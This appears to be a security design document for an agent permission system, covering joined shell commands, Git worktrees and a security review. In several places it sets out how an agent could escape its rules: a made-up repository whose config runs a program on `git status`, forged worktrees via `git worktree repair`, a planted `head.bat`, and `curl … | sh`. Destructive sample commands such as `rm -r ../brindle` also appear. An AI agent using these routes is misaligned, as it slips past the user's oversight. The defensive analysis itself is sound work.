**Brindle's own files** are looked for in each part from every directory that any `cd` of the command leads to, one after another (`cd /home && cd u`), whether the `cd` is before the part or after it. That is more than can happen, and needs no order. The last part's `cd` leads nowhere, since nothing runs after it. A `cd` alone goes home, which `own.rs` reads as `~`. One whose argument is no path (`cd -`, `popd`, `pushd` alone, `D:`, `-Path:x`) leads to a place that isn't known. That counts as Brindle's, so a person is asked. So do more than 8 directories, which four `cd`s to relative places make (decision 6).

*A path that stands alone* is a move for this check too: a first word with a divider in it and no other word. fish goes to such a directory, so `/home/u/.config/a && rm -r ../brindle` reached the files (run). Mostly it is a program, and it stays one everywhere else: `./check.sh && make` needs its two rules and no more. Four different scripts by relative paths before another part are more than 8 places, and wait for a person. This closes the gap that `own.rs` names (`cd ~ && rm -r .config`) for every command that can be divided.

**The worktrees.** `brindle-rules` takes them as values: `Facts.worktrees: Vec<String>`. The server reads them.

*What is read*, as files and never by running `git`, whose `config` can name programs:

1. From the session's directory upwards, at most 64 levels, the first `.git`. Whatever it is, nothing above it is looked at.
2. If it is a **directory**, that is the repository's, `C`, and the directory it is in is the main checkout.
3. If it is a **file** with `gitdir: G`, then `G/commondir` names the repository's directory `C`. `G` has to be `C/worktrees/NAME`, and `G/gitdir` has to name that same `.git` file. Else there are no worktrees. The main checkout is the directory of `C` when `C` is called `.git`.
4. `C/HEAD` has to be a file with `ref: refs/…` or a commit's id, as Git asks too. Else `mkdir /home/u/.git` would make `/home/u` a main checkout.
5. For each `C/worktrees/NAME/gitdir`, at most 64: it names `W/.git`, and that has to be a file whose `gitdir:` is `C/worktrees/NAME`. Then `W` counts, unless the main checkout is in it ("Faking one", below).

*How it is read.* This is stricter than the first draft, which took two names for one when the disk resolves them to one place:

- **No link is followed** to a file or a directory that is opened, in any part of its path, the session's own directory included. The list of names in `C/worktrees` is the one thing read by a path (below). With links followed, an agent makes `.git/worktrees/x` a link to another repository's real entry. Then that one's two sides name each other, and its worktree counts, with nothing written outside the project. The same goes for a link at `.git`, at `worktrees`, and at `gitdir`.
- **Names are compared as texts**, after `.` and `..` are taken off them, and on Windows without the case of ASCII letters. Since no name on the way may be a link, that is where the disk goes too. What is compared is what was opened, and what the rules get. Nothing can be put between a check of a file and its read, which go by one handle.
- **The names in `C/worktrees` are listed by its path**, right after it was looked at. That is the one place where a link could be put in between. Its names would then be another directory's, and each of them is opened with no link followed, so none counts that wouldn't. On Windows a link to a share would sign in there *(not run)*. Only a program of the agent's that runs at that moment can put one, and it can go to the share by itself. Listing through the handle would take unsafe code of its own on each platform, so a comment says this instead.
- **Only files of this user** are read, on Windows or of Administrators, as Git itself asks (`safe.directory`). In a directory that all may write (`/tmp`, `C:\`), somebody else could make a repository around the session's.
- **No other computer is looked at.** A path starts at `/` or at a drive's letter. Looking at a `\\host\share` that the agent wrote would sign in there. `follow_links` refuses a network drive.

Checked with Git 2.53: its files have these forms. It writes real paths with no link in them, also when the worktree is added through a link. With `worktree.useRelativePaths` both are relative, each to its own place.

| Case | What comes of it |
| --- | --- |
| Bare repository | its worktrees count. `C` isn't called `.git`, so there is no main checkout |
| Submodule | its `.git` names `…/modules/sub`, which has no `commondir`, so only the session's directory |
| `--separate-git-dir` | the same |
| Removed, locked, or on a disk that is gone | its `.git` can't be read, so it doesn't count |
| A worktree made in WSL and read from Windows, or the other way | its path isn't one here, so it doesn't count |
| Session in `/w/app`, repository in `/w` | the main checkout is `/w`, so `cd /w` is free. That is the proposal's decision |
| A bare repository that is called `.git` | the directory it is in counts as the main checkout. Only its `config` says that it is bare, and that isn't read |
| The session's directory goes through a link, or a `subst` drive | no worktrees. A person is asked about a `cd` to one |
| Another user's repository | the same |

**Faking one.** The agent can write in its project, and so in the repository's own directory. A directory outside counts only when a file in it, `W/.git`, names the project's entry back. So writes in the project alone make nothing outside it count:

- *An entry* that names `/home/u/other/.git` has nothing that names it back.
- *A `.git` file* in the project that points to a made-up `G`, with `commondir` set to another repository, fails step 3: `G` isn't in that repository's `worktrees`. One that points to another repository's real entry fails too, since that entry names another `.git`.
- *A link or a copy* of another repository's files: a link isn't followed, and the names in a copy, or in a hard link, are the other one's.
- *A worktree that Git forgot*, whose directory is still there with its `.git` file, counts again when its entry is written again. It was the user's, of this repository.

What an agent can still do needs a write outside the project, and so a rule, a person, or the agent's own settings that allow one:

- *Write `W/.git` itself.* It may write in `W` then.
- *Have Git write it.* `git worktree add DIR` does, which is what it is for. **`git worktree repair` does too** (run, Git 2.53): it writes a `.git` file into every directory that an entry names, also one that had none. So an agent that writes an entry for `/home/u/notes`, and then runs that harmless-looking command by a rule such as `runs("git worktree")` or with a person's yes, makes `/home/u/notes` a worktree. Nothing in the files tells it from a real one. `git init --separate-git-dir=/w/.git/worktrees/x DIR` writes the same file (run by the security review).

**None is taken that the repository's main checkout is in.** Hardly anybody has one there, and a made-up one is the worst case: with one `.git` file in `/home/u`, every project below it would count. It is the main checkout that is compared, and not the session's directory: a session in `/v/fix/.claude/worktrees/b` has the true worktree `/v/fix` around it. A bare repository has no main checkout, so nothing is refused there, and a directory beside the project can still be made one.

Such a directory gains the agent more than a `cd`. Each part that runs there still needs its rule, and Brindle's own files stay a person's, but the directory decides what some of those parts do: `cargo test` runs the `build.rs` that is there, and `git status` a program that the `config` of a repository there names. A rule for `git worktree` or `git init` lets the agent choose where its other rules count, and `docs/permission-rules.md` is to say so (decision 12).

**A repository that the agent made up in the project** (finding 1 of the security review). With `runs("git status")` and `.kind == "edit" and inside(.cwd)`, an agent writes `/w/evil/{HEAD,config,objects,refs}`, whose `config` names a program as `core.fsmonitor`, and asks for `cd /w/evil && git status`. Both are allowed, and Git runs the program. Codex could do it before this change, by naming `/w/evil` as the command's directory. For Claude it is new.

**The user decided on 2027-01-01: keep it, and document it.** A `cd` to any directory of the project or of a worktree stays free, with no hidden name on the way. `docs/permission-rules.md` and the README say what a rule for `git status` allows then, and name Git's own remedy, `git config --global safe.bareRepository explicit`. *Not taken:* a free `cd` to the top of the project and of a worktree only, which loses `cd /w/src && make`; and `runs` in doubt for `git` below a top.

Checked with Git 2.53 in a home of its own, each with a `config` that names a program:

| The folder | `git status`, `git diff` by default | With `explicit` |
| --- | --- | --- |
| is laid out as a repository itself (`HEAD`, `config`, …), and a folder below it | the program runs | refused: `cannot use bare repository` |
| has a `.git` folder with such a `config` | runs | **runs** |
| has a `.git` file that names such a folder, also one by `git init --separate-git-dir=store evil` | runs | **runs** |
| is a worktree of a bare repository that is called `repo.git`, by that one's `config` | runs | **runs** |
| is the project's top with its own `.git`, and `HEAD`, `config`, … beside it | nothing runs: `.git` counts first | the same |

A repository's own `config` can't turn the setting off. Real worktrees, also of a bare repository, go on working, and inside a bare repository Git then wants `--git-dir`. The setting is from Git 2.38.

So the setting closes only the first row. The second and the third need a `.git` in the folder. `inside(.cwd)` refuses to let an agent write one, since the name is hidden, but `.kind == "edit"` alone, `runs("cp")`, `runs("mv")`, and `runs("git init")` allow it. With `--separate-git-dir` the `config` is then in a folder with a plain name, which `inside` lets the agent edit. The documents say all of this, and a test holds the half that rules decide (`a_rule_for_git_status_reaches_a_repository_that_an_agent_made_up`).

Inside the project an agent can make a directory with a hidden name on the way count, such as `/w/.git/hooks`. It writes there anyway.

The rules themselves look at no disk. So a link that is put *below* a worktree, or in the place of one after it was read, is followed by the `cd`, as `inside` has it, and documented.

**When.** A read starts when a session with at least one `allow` rule starts, is adopted, or is given other rules, and whenever a tool call (`git::ends_work`) or a turn ends. A session has one read at a time and at most one more due. The result comes to the reducer as `Input::Worktrees`, and replaces the list.

- *A request never waits for a read.* It is decided by the list there is. With none yet, a `cd` to a worktree needs a rule.
- *A worktree that the agent just made* counts once the read after that tool call is done. That takes milliseconds, and the model's next request takes longer. If it doesn't, a person is asked once.
- *A stuck disk* holds its worker and nothing else. The list stays as it was. A worktree that was removed since is a directory that isn't there, so the `cd` fails.

The worker follows `process R8`: two places of its own in the core, apart from the searches', at most one a session; 250 ms, looked at before each name of a path; 64 levels, 64 worktrees, 4 KiB a file; only regular files, opened by `follow_links` with every link refused; under `catch_unwind`; and never joined. One that is too slow, or fails, keeps the last list, and the log says so once for each session and reason. The log also says when a session's list changed, with how many there are and no path. Two sessions on a dead file server stop the reads of the others, whose lists then go stale, so a person is asked more often. R8 gets a sentence with these bounds.

*Rejected:* reading at the request, which would hold the reducer or the request on a disk. `git worktree list`, which needs a process and trusts the repository's `config`. The git state's reader (`git_reads.rs`), which reads only for a client that watches. Keeping the list in the checkpoint: it is read again in a moment.

### 8. `head`, `tail`, and `wc`

After a `|` only, as the part's first word exactly, with nothing but these:

| Program | Arguments |
| --- | --- |
| `head`, `tail` | `-N`; `-n N`, `-nN`, `-c N`, `-cN`; `--lines=N`, `--bytes=N`; `-q`, `-v`. In the long forms and after `-n` or `-c`, `N` may have a `+` or a `-` before it |
| `wc` | `-l`, `-w`, `-c`, `-m`, `-L`, or several in one (`-lw`); `--lines`, `--words`, `--bytes`, `--chars` |

`N` is 1 to 9 digits. A last `2>&1` is taken. A number alone is **a file's name**: `tail 20` and `wc -l 5` look for files called `20` and `5` (checked), so a bare number counts only right after `-n` or `-c`. Not taken: `tail +5`, which is a file in newer versions; `-f`, `-F`, `--follow`, and `--pid`, which never end; and `--files0-from`, which reads files.

**Not in an unknown shell on Windows.** Windows has none of the three, and `cmd` runs a `head.bat` of the current directory for `head` *(run on Windows)*, so `cargo test | head -5` may run one that an allowed edit wrote. Beside a rule by a bare name that is nothing new: the agent could write a `cargo.bat` (README, "What isn't protected"). It is beside one that names its program by its whole path. So there the three need a rule as any command does. PowerShell 5.1 and 7 don't find it, and Git Bash runs its own `/usr/bin/head` *(run on Windows)*. In the captures this is every agent but Claude and Codex on Windows.

### 9. The outcome, the log, and the protocol

A `RuledBy` that is one rule holds an `allow` or a `deny`. `PermissionOutcome::Ruled` isn't in v0.4.0: #373 landed after it. So it may change in place. Yet the additive form costs nothing and lets logs from development builds read on:

```rust
Ruled { option: String, by: RuledBy }
/// One rule, or the two or more that allowed a command's parts.
pub enum RuledBy { One(RuleRef), Parts(AllowedParts) }
```

On the wire it is today's `rule`, and with more than one a list `also` of the rest: `{"option": "a", "rule": {…}, "also": [{…}]}`.

- One rule encodes to the same bytes as today, and the fixture `answered-by-a-rule.json` stays.
- `AllowedParts` has 2 to 32 rules (16 parts in two readings), all with `decision: allow`, and none twice, by its list and number. Only its constructor makes one, so a denial by several rules can't be written. Rules that it refuses allow nothing together, and the request waits for a person. A decoder that meets such a list refuses the event as any malformed one (`railway R5`).
- A client from before this change reads `rule` and ignores `also`. It names the first rule only. That is additive under `process R4` and needs no new version.
- `acp/limits.rs`: `RULE_REF` counts 32 times in the two events that hold an outcome. The fold, `refused()`, the fuzz test, and the dump's word (`rule:allow:tests,git reads`) follow.

`RuleTried::Waits` gains an optional `command`, the text that `.command` is for this request, sent only when it isn't the one in the log. `RuleAllows` gains `parts`: `{"kind": "parts", "each": [{"words": "cargo build", "short": true}]}`. An older client drops a kind that it doesn't know, which it does today.

**Core restart, crash, and upgrade** (`process R1`–`R3`, `R12`): the outcome is in the log and its checkpoint, as today. A checkpoint by an older core has no `also`. The worktrees are in memory only: a new core reads them again when it adopts the session, and asks a person until then. `HeardCalls` is in the checkpoint with the tool's name, so the shell is known after a restart too. When it can't be read, the call is a person's, as today. A crash or a quit of Brindle changes nothing, since the server decides.

### 10. What the line says

`ruled_words` takes `RuledBy`:

- one rule: as today, `Allowed by rule "tests"`;
- several: `Allowed by rules "tests" and "git reads"`, and `Allowed by rules "a", "b", and 3 (global)` with one that has no name.

Each rule stands once, in the order of the parts. Two rules with one name are said once too, so `Allowed by rule "tests"` may stand for both: a name said twice would tell nobody which is which. The log and the dump keep each. `RULES_NAMED` and "and by N more" go, since the user decided that every rule is named. Names are at most 80 characters and come from the user's config, so nothing that the agent sends is in these words.

**The wrap (gap G50, approved 2027-01-01).** A trace line draws its description whole and on one line (`flex_none`, `whitespace_nowrap` in `ui/src/components/trace.rs`), so a long one runs out of a narrow zone. The line gets a second form: a rule's words **always** stand on a line of their own below the title, from the title's left edge, over as many lines as they need. That is so in a wide zone and with a single rule too, so that a line doesn't change its form with the zone's width. The title goes on being cut with an ellipsis, the icon and the chevron stay on the first line, and a summary such as `exit 0` stays beside the title.

### 11. Suggestions

For a joined command:

1. The whole text, as today: `.command == "…"` and where it runs. For Codex, inner.
2. One filter for the parts that need a rule, when `any_arguments` has one for **each**: these, each once, joined with `or`. Two or more with limits on their arguments share one copy of the limit:
   `(runs("cargo build") or runs("cargo test")) and (.command | contains("--") or contains("/") or contains("\\") or contains(".toml") | not)`. Its label: `cargo build and cargo test, with any arguments but long options and paths`.

Each is offered only if `decide` allows the request by that rule alone, as today. This also covers the second reading and the parts after a `|`. When all parts need the same one, it is today's suggestion for a single command.

A `cd` that isn't free, and any program outside today's two lists, leave the first suggestion only. The lists don't grow.

### 12. Warnings and the documents

- `DenyWithRuns` says today that "`cd x && rm …` is asked about and not denied", which isn't true any more. New: "Use `mentions`, or `env rm …` is asked about and not denied". The test of what a warning advises follows.
- New, for an `allow` that reads `.rawInput` and names a command by it: no warning. It matches nothing of a joined command, which is the safe side, and the document says it.
- New, `LostInParts`, for an `allow` that goes by what isn't in the command's text, or by its length: "A joined command is tried part by part, so `a | sh` passes a test that `| sh` isn't in it. Name what is allowed with `runs`". It is for `contains`, `startswith`, `endswith`, and `==` that must be false, `!=`, two tests of the command that must not hold together, and `length`. It isn't for `mentions("rm") | not`, since a word is in the whole only if it is in a part, nor for a test beside a `runs` that must hold with it: there each part has to be that command, and Brindle suggests such rules itself (decision 11).
- `NotRuns`, `PartOfACommand`, `AnyDirectory`, and `Everything` stay true, and keep their words.
- `docs/permission-rules.md`: how a joined command is decided, with what isn't divided; `runs` for paths and parts; `mentions` and `\`; `.command`, `.directory`, `.title`, and `.rawInput` for a part; Codex's row in "What each agent sends"; what `==` compares; `head`, `tail`, and `wc`, and where they need a rule (decision 8); the worktrees, that a rule for `git worktree` or `git init` lets the agent make others, by `git worktree add`, `git worktree repair`, and `git init --separate-git-dir` (decision 7), and that a shell may keep the directory of a `cd` for later calls; and the limits of 16 parts, 8 KiB, and 8 directories.
- The same document, after the security review: `.directory` and `.cwd` have no divider at the end and none twice, and a rule has to write them so; `mentions` of a path finds it after a `cd` too; on Windows, `//` outside a URL is no simple command; the new warning; and that **a rule by the command's text alone** (`.command == "cargo test"`, or `startswith`) **allows a part in a directory that isn't known**, as after `cd /tmp/x &&` beside `runs("cd")`, while `runs` and a rule with `.directory` don't. And an example: `cargo test 2>&1 | tail -20` with `runs("cargo test")`.
- README, "What isn't protected": two programs that are each allowed may do together what neither does alone (`curl … | sh` with a rule for each), the lists of decision 5 aren't whole, and `head` as above.

## Layers

| Part | Kind | Where |
| --- | --- | --- |
| The division, free parts | pure, shared | `rules/src/parts.rs`, new |
| `Shell`, Codex's wrapper, the join | pure, shared | `rules/src/shell.rs`, new |
| Words with `\`, `runs`, `mentions`, one form for paths | pure, shared | `rules/src/{command, path, run}.rs` |
| `mentions` of a path through its directory | pure, shared | `rules/src/relative.rs`, new |
| The request's texts and parts, own files, `decide`, `suggest`, `lint` | pure, shared | `rules/src/{request, own, decide, suggest, lint}.rs` |
| `RuledBy` | shared, wire | `brindle-transcript` |
| `RuleTried.command`, `RuleAllows::Parts` | wire | `brindle-remote-protocol` |
| Which shell a request has, `Input::Worktrees`, the outcome | pure | `remote-agent/src/acp/reduce/rules.rs` |
| Which worktrees count, over a reader that it is given | pure | `remote-agent/src/server/core/worktrees.rs`, new, as `dirs.rs` is |
| When to read, the worker, the files | shell | `remote-agent/src/server/core/worktree_reads.rs`, new |
| The words of the line, the labels | pure | `src/agent/model/rules.rs`, `src/rule_editor/model.rs` |
| The wrapped line | component | `ui/src/components/{trace, tool}.rs` |

The rules this rests on: `fcis R1`–`R3` (pure decisions, time and files given in), `types` (closed `Shell`, `Needs`, `RunsIn`, and `RuledBy`), `railway R3` and `R5`, `ports R3` (no new dependency) and `R4` (no new `cfg`: the style of a path comes from the session's directory), `process R4`–`R6`, `R8`, and `R19`. R8 and R19 change in their document, in the commits that need it: R8 by the worker above, and R19's "by a rule that the user wrote" to "by rules", with a joined command and Codex's wrapper in its list of what is one plain thing. Neither is an exception with an end, beyond those that stand.

**Expected failures, and where they show:** a wrapper, a part, a worktree, or a shell that can't be read isn't an error. The request waits for a person, as it does today. A read that fails or takes too long is one line in the server's log for each session and reason. Running out of steps names the rule in the conversation, as today.

## Design system

| Part | Follows | Difference |
| --- | --- | --- |
| The decided line | the trace line, AI Elements' Tool, https://ui.shadcn.com/docs/ai-elements/radix/tool | **gap G50, approved 2027-01-01:** a rule's words stand below the title, always, and wrap |
| An answered request with no call | Confirmation, https://ui.shadcn.com/docs/ai-elements/radix/confirmation | its accepted label didn't wrap (task 6.2), so a rule's words stand below its title as on a call's line, by the same G50, approved 2027-01-01 |
| The second suggestion | an item of today's Radio Group, https://ui.shadcn.com/docs/components/radio-group | none |

## What the user decided on the design's questions (2027-01-01)

1. **Where a rule's words stand (G50).** Always on their own line below the call's title, also in a wide zone and with a single rule, wrapping over as many lines as they need (decision 10).
2. **A command whose own directory is a worktree.** It counts for `runs`, as `cd WORKTREE && …` does (decision 7).
3. **`"C:\a\b"` in Claude's Bash on Windows.** Taken: in double quotes, before a letter or a digit only (decision 3).
4. **A made-up repository below the top, and a rule for `git status`** (asked after the security review). The free `cd` stays, and the documents tell of the risk and of `safe.bareRepository` (decision 7).

## Risks / Trade-offs

- **[Two parts do together what neither does alone]** → parts that change the shell aren't taken before others, a part after a `|` needs a `runs`, and the document says what is left.
- **[A shell reads a text in a way that nobody tried]** → one strict reading for all, no sign in quotes, a fuzz test against bash and PowerShell (task 2.3), and a security review.
- **[On Linux, codex-acp hides which shell runs a command]** It takes `/any/path/bash -lc` off before it asks, and the model can name that path. So a simple command may already be read by a program the agent wrote. That is so today, and this change neither widens nor closes it. Brindle can't see it from the request.
- **[Claude's `toolName` changes its meaning]** → its names are pinned in `known.rs`, and a wrong one could at most let a `\` into a word.
- **[Claude's shell keeps its directory between calls]** After an allowed `cd /w/sub && ls`, a later `make` may run in `/w/sub`, and its request doesn't say so. So a rule with `.directory == null` and `.cwd == "/w"` holds for the project and its worktrees, and not for `/w` alone. The same was so after a `cd` that a person allowed. `docs/permission-rules.md` says it (decision 12).
- **[fish takes a directory's name for a `cd`]** (run: `fish -c '/usr && pwd'`; bash and zsh don't when they run a text.) A rule would have to allow the directory as a command, as `runs("rm") | not` does. A first word that ends in `/` or `..` leaves the directory `Unknown`. A plain `/usr` can't be told from a program, so for rules the parts after it count as run where they were. For Brindle's own files it is taken for a move (decision 7).
- **[A list of worktrees is a moment old]** → what is in it was named by both sides, and a directory that isn't there makes the `cd` fail.
- **[More texts to try cost more steps]** → bounds on the parts, the text, and the directories, and running out asks a person.

## Migration Plan

Nothing to migrate. Rules stay as they are written, and more requests are decided by them. The change note says that existing rules allow joined commands, and Codex's commands on Windows. Going back to an older build reads the newer logs, and names the first rule only.
